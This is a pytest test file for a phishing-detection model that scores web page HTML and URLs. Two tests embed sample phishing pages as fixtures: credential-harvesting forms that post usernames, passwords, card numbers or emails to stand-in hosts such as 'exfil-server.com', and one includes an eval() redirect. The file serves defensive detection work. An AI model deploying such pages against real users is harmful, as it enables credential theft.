import pytest
import sys
from pathlib import Path
import pandas as pd
from huggingface_hub import hf_hub_download

BASE_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BASE_DIR / "backend"))
sys.path.insert(0, str(BASE_DIR / "backend" / "ml"))

from app.services.hybrid_ml import score_html_content, score_hybrid


def test_score_html_content_phishing():
    phish_html = (
        "<html><head><title>Verify Your Bank Account</title></head><body>"
        "<form action='https://malicious-dropzone.net/post' method='POST'>"
        "  <input type='text' name='username' />"
        "  <input type='password' name='password' />"
        "  <input type='text' name='credit_card' />"
        "  <input type='submit' value='Submit' />"
        "</form>"
        "<script>eval('location.href=\"https://dropzone.net\";');</script>"
        "</body></html>"
    )
    result = score_html_content(phish_html, url="https://auth-check.xyz/login")
    assert result["available"] is True
    assert result["phishing_probability"] >= 0.50
    assert result["prediction"] == "phishing"
    assert result["features"]["html_has_password_field"] == 1
    assert result["features"]["html_has_external_form_action"] == 1


def test_score_html_content_benign():
    # Test against an authentic cached benign webpage from the test partition
    p = hf_hub_download(repo_id="phreshphish/phreshphish", filename="data/test-000.parquet", repo_type="dataset")
    df = pd.read_parquet(p)
    benign_sample = df[df["label"] == "benign"].iloc[0]
    
    result = score_html_content(benign_sample["html"], url=benign_sample["url"])
    assert result["available"] is True
    assert result["phishing_probability"] < 0.50
    assert result["prediction"] == "benign"


def test_score_hybrid_cloaked_detection():
    # URL looks benign (clean Wikipedia-like URL)
    benign_url = "https://clean-documentation-portal.org/wiki/Overview"
    
    # But HTML is a phishing credential harvester
    phish_html = (
        "<html><head><title>Sign In - Account Suspended</title></head><body>"
        "<form action='https://exfil-server.com/collect' method='POST'>"
        "  <input type='text' name='email' />"
        "  <input type='password' name='passwd' />"
        "  <input type='submit' value='Unlock' />"
        "</form>"
        "</body></html>"
    )
    
    # Provide low URL risk
    hybrid = score_hybrid(benign_url, html_content=phish_html, url_phishing_p=0.10)
    
    assert hybrid["is_cloaked_detected"] is True
    assert hybrid["agreement"] == "CLOAKED_RECOVERED"
    assert hybrid["hybrid_prediction"] == "phishing"
    assert hybrid["hybrid_phishing_probability"] >= 0.70
